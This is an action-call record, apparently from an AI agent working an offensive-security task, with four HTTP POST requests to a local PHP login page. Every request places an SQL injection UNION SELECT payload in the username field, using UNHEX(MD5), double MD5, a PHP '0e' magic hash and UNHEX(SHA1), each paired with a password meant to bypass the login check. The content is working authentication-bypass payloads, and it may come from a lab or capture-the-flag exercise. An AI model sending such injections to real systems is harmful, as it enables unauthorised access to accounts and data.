# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"t_unhex_md5","params":{"form":{"password":"pass1234","submit":"submit","username":"x' UNION SELECT UNHEX(MD5('pass1234')) -- -"},"max-body-size":256,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"测试原始二进制 md5 比较","tool_name":"do_http_request"},{"identifier":"t_double_md5","params":{"form":{"password":"ab56b4d92b40713acc5af89985d4b786","submit":"submit","username":"x' UNION SELECT MD5(MD5('pass1234')) -- -"},"max-body-size":256,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"测试双重 md5 比较","tool_name":"do_http_request"},{"identifier":"t_magic_0e","params":{"form":{"password":"240610708","submit":"submit","username":"x' UNION SELECT '0e123456789012345678901234567890' -- -"},"max-body-size":256,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"测试 PHP 松散比较魔术哈希","tool_name":"do_http_request"},{"identifier":"t_unhex_sha1","params":{"form":{"password":"pass1234","submit":"submit","username":"x' UNION SELECT UNHEX(SHA1('pass1234')) -- -"},"max-body-size":256,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"测试原始二进制 sha1 比较","tool_name":"do_http_request"}],"identifier":"test_compare_transformations"}
```

